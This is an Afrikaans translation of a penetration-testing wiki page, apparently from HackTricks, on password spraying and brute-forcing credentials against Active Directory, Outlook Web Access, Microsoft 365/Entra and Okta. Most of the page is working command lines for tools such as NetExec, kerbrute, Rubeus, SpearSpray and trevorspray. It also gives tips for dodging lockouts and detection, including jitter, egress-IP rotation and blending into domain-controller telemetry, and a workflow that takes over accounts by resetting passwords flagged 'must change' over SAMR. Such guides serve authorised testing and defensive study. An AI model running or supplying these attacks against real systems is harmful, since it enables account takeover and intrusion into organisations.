# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Wagwoordbespuiting / Brute Force

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**Wagwoordbespuiting**

Sodra jy verskeie **geldige gebruikersname** gevind het, kan jy die **mees algemene wagwoorde** (hou die wagwoordbeleid van die omgewing in gedagte) met elkeen van die ontdekte gebruikers probeer.\
By **verstek** is die **minimum** **wagwoord** **lengte** **7**.

Lyste van algemene gebruikersname kan ook nuttig wees: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Let daarop dat jy **sommige rekeninge kan sluit as jy verskeie verkeerde wagwoorde probeer** (by verstek meer as 10).

### <span class="translation-source-anchor" id="kry-password-policy"></span><span class="translation-source-anchor" id="get-password-policy"></span>Kry wagwoordbeleid

As jy sekere gebruikerbewyse of ’n shell as ’n domeingebruiker het, kan jy **die wagwoordbeleid kry met**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-vanaf-linux-of-almal"></span><span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Uitbuiting vanaf Linux (of almal)

- Gebruik **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Gebruik **NetExec (CME successor)** vir geteikende wagwoordbespuiting met min geraas oor SMB/WinRM:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Deur [**kerbrute**](https://github.com/ropnop/kerbrute) (Go) te gebruik

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(jy kan die aantal pogings aandui om rekeninguitsluitings te vermy):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Gebruik [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (python) - NIE AANBEVEEL NIE, WERK SOMS NIE<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Met die `scanner/smb/smb_login`-module van **Metasploit**:

![Wagwoordbespuiting - Brute-force: Met die scanner/smb/smb login-module van Metasploit](<../../images/image (745).png>)

- Met behulp van **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Vanaf Windows

- Met ’n weergawe van [Rubeus](https://github.com/Zer1t0/Rubeus) met die brute-module:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Met [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (Dit kan by verstek gebruikers uit die domein genereer, die wagwoordbeleid van die domein verkry en pogings daarvolgens beperk):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Met [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identifiseer-en-neem-password-must-change-at-next-logon-rekeninge-oor-samr"></span><span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Identifiseer en neem rekeninge oor wat “Wagwoord moet by volgende aanmelding verander word” aandui (SAMR)

’n Lae-geraas-tegniek is om ’n onskadelike/leë wagwoord te spuit en rekeninge op te spoor wat STATUS_PASSWORD_MUST_CHANGE teruggee, wat aandui dat die wagwoord verpligtend verval het en verander kan word sonder om die ou een te ken.<sup>[[9]](#references)[[10]](#references)</sup>

Werkvloei:
- Lys gebruikers (RID-bruteeraanval via SAMR) om die teikenlys saam te stel:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Spuit ’n leë wagwoord en gaan voort met treffers om rekeninge vas te lê wat by die volgende aanmelding moet verander:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Verander vir elke treffer die wagwoord via SAMR met NetExec se module (geen ou wagwoord nodig wanneer "must change" gestel is):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Operasionele notas:
- Maak seker dat jou gasheer se klok met die DC gesinchroniseer is voor Kerberos-gebaseerde bewerkings: `sudo ntpdate <dc_fqdn>`.
- ’n [+] sonder (Pwn3d!) in sommige modules (bv. RDP/WinRM) beteken dat die aanmeldbewyse geldig is, maar dat die rekening nie interaktiewe aanmeldregte het nie.

## <span class="translation-source-anchor" id="brute-force"></span>Brute force-aanvalle

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-met-ldap-teikening-en-pso-bewuste-throttling-spearspray"></span><span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Kerberos-pre-auth-sproei met LDAP-teikening en PSO-bewuste beperking (SpearSpray)

Kerberos-pre-auth-gebaseerde sproeiwerk verminder geraas teenoor SMB/NTLM/LDAP-bindpogings en stem beter ooreen met AD-rekeninguitsluitbeleide. SpearSpray kombineer LDAP-gedrewe teikening, ’n patroon-enjin en beleidsbewustheid (domeinbeleid + PSO’s + ’n badPwdCount-buffer) om presies en veilig te sproei. Dit kan ook gekompromitteerde principals in Neo4j merk vir BloodHound-padbeplanning.<sup>[[1]](#references)</sup>

Sleutelidees:
- LDAP-gebruikerontdekking met paginering en LDAPS-ondersteuning, met die opsie om pasgemaakte LDAP-filters te gebruik.
- Domeinuitsluitbeleid + PSO-bewuste filtering om ’n konfigureerbare pogingsbuffer (drempel) oor te laat en te voorkom dat gebruikers uitgesluit word.
- Kerberos-pre-auth-validering met vinnige gssapi-bindings (genereer 4768/4771 op DC’s in plaas van 4625).
- Patroongebaseerde, per-gebruiker wagwoordgenerering met veranderlikes soos name en tydelike waardes wat van elke gebruiker se pwdLastSet afgelei word.
- Deursetbeheer met drade, jitter en maksimum versoeke per sekonde.
- Opsionele Neo4j-integrasie om gebruikers wat jy besit vir BloodHound te merk.

Basiese gebruik en ontdekking:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Teikenkeuse en patroonbeheer:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Stealth- en veiligheidskontroles:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Neo4j/BloodHound-verryking:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Oorsig van die patroonstelsel (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Beskikbare veranderlikes sluit in:
- {name}, {samaccountname}
- Tydswaardes van elke gebruiker se pwdLastSet (of whenCreated): {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Samestellingshelpers en organisasietoken: {separator}, {suffix}, {extra}

Operasionele notas:
- Verkies navrae aan die PDC-emulator met -dc om die mees gesaghebbende badPwdCount- en beleidsverwante inligting te lees.
- badPwdCount-terugstellings word by die volgende poging ná die waarnemingsvenster geaktiveer; gebruik die drempel en tydsberekening om veilig te bly.
- Kerberos-voorafverifikasiepogings verskyn as 4768/4771 in DC-telemetrie; gebruik willekeurige vertragings en koersbeperking om onopvallend in te meng.

> Wenk: SpearSpray se verstek LDAP-bladsygrootte is 200; pas dit met -lps aan soos nodig.

## Outlook Web Access

Daar is verskeie nutsmiddels om **wagwoorde teen Outlook te bespuit**.

- Met [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- met [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Met [Ruler](https://github.com/sensepost/ruler) (betroubaar!)<sup>[[5]](#references)</sup>
- Met [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (Powershell)
- Met [MailSniper](https://github.com/dafthack/MailSniper) (Powershell)

Om enige van hierdie nutsmiddels te gebruik, het jy ’n gebruikerslys en ’n wagwoord / ’n klein lys wagwoorde nodig om te bespuit.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

Vir wolk-sproei moet jy eers bepaal of die tenant **managed**, **federated** of **hybrid** is, want die endpoint en die uitsluitgedrag kan verskil van dié van on-prem AD. In Microsoft Entra verander **Smart Lockout** hoe herhaalde raaiskote die uitsluitbegroting opgebruik:<sup>[[7]](#references)</sup>

- Deur **dieselfde verkeerde wagwoord** te herhaal, word die uitsluitingteller nie aanhoudend verhoog nie, maar deur **nuwe kandidate** te probeer, word dit wel verhoog.
- **Bekende** en **onbekende** liggings het **afsonderlike** tellers.
- Tenants wat **pass-through authentication (PTA)** gebruik, trek nie voordeel uit die nasporing van hashes van verkeerde wagwoorde nie; behandel hulle dus eerder soos klassieke teikens wat sensitief is vir uitsluiting.

Spuit in die praktyk **een wagwoord per rondte**, laat genoeg tyd tussen rondtes, en verkies nutsmiddels wat die tenant se werklike verifikasiestroom kan ontdek voordat raaiskote gestuur word.

- Met [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray) kan jy die tenant verken, die `token_endpoint` ontdek, `msol`/`adfs`/`owa`/`okta` spuit, en verkeer deur verskeie uitgaande IP-adresse roteer:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Met [**Spray365**](https://github.com/MarkoH17/Spray365) kan jy vooraf ’n hervatbare **uitvoeringsplan** opstel, die auth-volgorde ewekansig maak en ’n **minimum vertraging per gebruiker** afdwing om buite die uitsluitingsvenster te bly:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Met [**o365spray**](https://github.com/0xZDH/o365spray) kan jy die tenant valideer, gebruikers opsom met modules soos `onedrive`, en via `oauth2` of `adfs` spray, terwyl jy **een poging per gebruiker** per uitsluitvenster hou. As jy reeds ’n FireProx API het, gee dit met `--proxy-url` deur om die bron-IP’s te versprei:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Onlangse operateurstaktieke het ook begin fokus op **verspreide wolk-wagwoordbespuiting**. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) ondersteun tydvensters, die vermenging van wagwoorde, ADFS/M365-wagwoordbespuiting en outomatiese data-eksfiltrasie ná verifikasie. Onlangse misbruik in die werklike wêreld het ook **Microsoft Teams API**-rekeningenumerasie en **AWS-streekrotasie** gebruik om spuitgolwe oor verskeie geografiese brongebiede te versprei.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [SpearSpray – Verbeter jou Active Directory-wagwoordbespuiting met gebruikersintelligensie](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Kerberos-bruteforsering met Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – ’n Wagwoordbespuitingsnutsding vir Active Directory-bewyse](https://github.com/Greenwolf/Spray)
- [4] [Active Directory-wagwoordbespuiting](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Wagwoordbespuiting van Outlook Web Access: afstandsdop](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Wagwoordbespuiting en ander pret met RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Microsoft Entra-slimsluiting](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: Aanvallers ontketen TeamFiltration: rekeningoornameveldtog](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: van spuitaanval tot gMSA tot DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — Anonieme LDAP → Wagwoordbespuiting → SeBackupPrivilege → Domeinadministrateur](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
